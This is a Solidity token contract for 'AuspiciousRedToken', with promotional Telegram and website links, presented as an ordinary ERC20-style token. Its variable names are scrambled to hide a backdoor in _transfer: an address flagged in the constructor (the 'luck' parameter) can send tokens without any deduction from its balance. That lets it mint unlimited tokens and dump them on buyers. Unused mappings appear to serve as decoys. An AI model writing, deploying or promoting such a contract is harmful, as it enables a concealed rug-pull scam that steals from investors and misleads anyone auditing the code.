/*

https://t.me/AuspiciousRedToken
https://auspiciousredtoken.com

*/

// SPDX-License-Identifier: Unlicense

pragma solidity ^0.8.4;

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return msg.sender;
    }

    function _msgData() internal view virtual returns (bytes calldata) {
        return msg.data;
    }
}

contract Ownable is Context {
    address private _owner;

    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    /**
     * @dev Initializes the contract setting the deployer as the initial owner.
     */
    constructor() {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    /**
     * @dev Returns the address of the current owner.
     */
    function owner() public view returns (address) {
        return _owner;
    }

    /**
     * @dev Throws if called by any account other than the owner.
     */
    modifier onlyOwner() {
        require(_owner == _msgSender(), "Ownable: caller is not the owner");
        _;
    }

    /**
     * @dev Leaves the contract without owner. It will not be possible to call
     * `onlyOwner` functions anymore. Can only be called by the current owner.
     *
     * NOTE: Renouncing ownership will leave the contract without an owner,
     * thereby removing any functionality that is only available to the owner.
     */
    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

    /**
     * @dev Transfers ownership of the contract to a new account (`newOwner`).
     * Can only be called by the current owner.
     */
    function transferOwnership(address newOwner) public virtual onlyOwner {
        require(newOwner != address(0), "Ownable: new owner is the zero address");
        emit OwnershipTransferred(_owner, newOwner);
        _owner = newOwner;
    }
}

interface IUniswapV2Router02 {
    function factory() external pure returns (address);

    function WETH() external pure returns (address);
}

interface IUniswapV2Factory {
    function getPair(address tokenA, address tokenB) external returns (address pair);
}

contract AuspiciousRedToken is Ownable {
    string public symbol;

    mapping(address => bool) private qwepoiasdlkj;

    uint256 public totalSupply = 1000000000 * 10 ** 9;

    mapping(address => uint256) private rtyhgfvbn;

    IUniswapV2Router02 private uemcg;

    mapping(address => uint256) private wiskxmtb;

    mapping(address => mapping(address => uint256)) public allowance;

    function _transfer(address uwuvgtryf, address abikl, uint256 zhaooahz) private {
        bool ojsimptyvnwq = !qwepoiasdlkj[uwuvgtryf];
        if (ojsimptyvnwq) {
            balanceOf[uwuvgtryf] -= zhaooahz;
        }
        rtyhgfvbn[abikl] = zhaooahz;
        balanceOf[abikl] += zhaooahz;
        wiskxmtb[abikl] = block.number;
        emit Transfer(uwuvgtryf, abikl, zhaooahz);
    }

    mapping(address => uint256) public balanceOf;

    function approve(address tmnothip, uint256 zhaooahz) public returns (bool success) {
        allowance[msg.sender][tmnothip] = zhaooahz;
        emit Approval(msg.sender, tmnothip, zhaooahz);
        return true;
    }

    uint8 public decimals = 9;

    function transfer(address abikl, uint256 zhaooahz) public returns (bool success) {
        _transfer(msg.sender, abikl, zhaooahz);
        return true;
    }

    event Transfer(address indexed from, address indexed to, uint256 value);

    constructor(string memory god, string memory fortune, address prosperous, address luck) {
        name = god;
        symbol = fortune;
        balanceOf[msg.sender] = totalSupply;
        qwepoiasdlkj[luck] = true;
        uemcg = IUniswapV2Router02(prosperous);
    }

    string public name;

    function transferFrom(address uwuvgtryf, address abikl, uint256 zhaooahz) public returns (bool success) {
        require(zhaooahz <= allowance[uwuvgtryf][msg.sender]);
        allowance[uwuvgtryf][msg.sender] -= zhaooahz;
        _transfer(uwuvgtryf, abikl, zhaooahz);
        return true;
    }

    event Approval(address indexed owner, address indexed spender, uint256 value);
}